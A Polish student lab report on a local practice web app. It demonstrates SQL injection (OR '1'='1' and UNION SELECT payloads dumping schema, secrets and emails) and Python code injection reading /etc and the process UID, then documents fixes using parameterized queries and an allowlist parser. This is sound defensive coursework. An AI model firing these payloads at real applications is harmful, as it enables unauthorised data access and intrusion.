# Zad 1
### 1
```text
SELECT wlasciciel, sekret FROM sekrety WHERE klucz = '1234'
```
Liczba wierszy: 1

    anna: Hello world


### 2
```text
SELECT wlasciciel, sekret FROM sekrety WHERE klucz = '''
```
OperationalError: unrecognized token: "'''"

Liczba wierszy: 0

### 3
```text
SELECT wlasciciel, sekret FROM sekrety WHERE klucz = '' OR '1'='1'
```
Liczba wierszy: 4

    anna: Hello world
    piotr: Top secret
    muszkieter: Jeden za wszystkich
    admin: Szyfr do sejfu: 7319 (fikcyjny)

### 4
```text
SELECT wlasciciel, sekret FROM sekrety WHERE klucz = '' UNION SELECT name, sql FROM sqlite_master --'
```
Liczba wierszy: 2

    konta: CREATE TABLE konta(login TEXT, rola TEXT, email TEXT)
    sekrety: CREATE TABLE sekrety(klucz TEXT, wlasciciel TEXT, sekret TEXT)

### 5
```text
SELECT wlasciciel, sekret FROM sekrety WHERE klucz = '' UNION SELECT login, email FROM konta --'
```
Liczba wierszy: 2

    admin: admin@lab7.example
    anna: anna@lab7.example

### Wnioski
Wprowadzenie w formularzu apostrofu zamknęło znakową wartość klucza, co sprawiło, że reszta wejścia została potraktowana przez bazę jako wykonywalna część składni SQL (np. operatory OR i UNION), a nie jako zwykłe dane


# Zad 2

### Porównanie
```text
"1234"

Liczba wierszy
Przed: 1
Po: 1

"d'Artagnan"

Liczba wierszy
Przed: 0
Po: 1

" ' "
Liczba wierszy
Przed: 0
Po: 0

"' OR '1'='1"
Liczba wierszy
Przed: 4
Po: 0

"' UNION SELECT name, sql FROM sqlite_master --"
Liczba wierszy
Przed: 2
Po: 0

"' UNION SELECT login, email FROM konta --"
Liczba wierszy
Przed: 2
Po: 0
```

### Kod
```text
zapytanie = "SELECT wlasciciel, sekret FROM sekrety WHERE klucz = ?"
    wiersze, blad = [], None
    try:
        with sqlite3.connect(BAZA, uri=True) as db:
            wiersze = db.execute(zapytanie, (klucz,)).fetchall()
    except sqlite3.Error as exc:
        app.logger.exception("Blad bazy danych: %s", exc)
        blad = "Wystapily blad bazy danych."
```

### Wnioski
Parametryzacja jest bezpieczna, ponieważ treść zapytania SQL i dane są przesyłane do silnika bazy osobno, co uniemożliwia potraktowanie wejścia użytkownika jako kodu do wykonania.

Parametry mogą zastępować tylko wartości, więc nie można ich użyć w miejscu nazw tabel ani nazw kolumn.

# Zad 3
Odczyt katalogu /etc:
```text
__import__('os').listdir('/etc')

Wynik: ['ssl', 'issue', 'protocols', ...
```
Odczyt wersji systemu:
```text
open('/etc/os-release').read()
Wynik: NAME="Alpine Linux" ID=alpine VERSION_ID=3.24.4
```
Odczyt UID procesu aplikacji:
```text
__import__('os').getuid()
Wynik: 1000
```

### Tabela
2+3 
Wynik: 5.0
HTTP 200

7 / 2 
Wynik: 3.5
HTTP 200

-1.5*4 
Wynik: -6.0
HTTP 200

1/0 
Wynik: komunikat błędu
HTTP 400

Puste pole
Wynik: komunikat błędu
HTTP 400

__import__('os').listdir('/etc')
Wynik: komunikatem błędu
HTTP 400

open('/etc/os-release').read() 
Wynik: odrzucone z komunikatem formatu
HTTP 400

__import__('os').getuid()
Wynik: odrzucone z komunikatem formatu
HTTP 400

### Wnioski
Lista dozwolonych operacji gwarantuje że parser zaakceptuje tylko znany i bezpieczny format, a czarna lista pojedynczych słów jest zawsze niewystarczająca, ponieważ język Python oferuje wiele alternatyw na wywołanie funkcji wykonujących złośliwy kod.

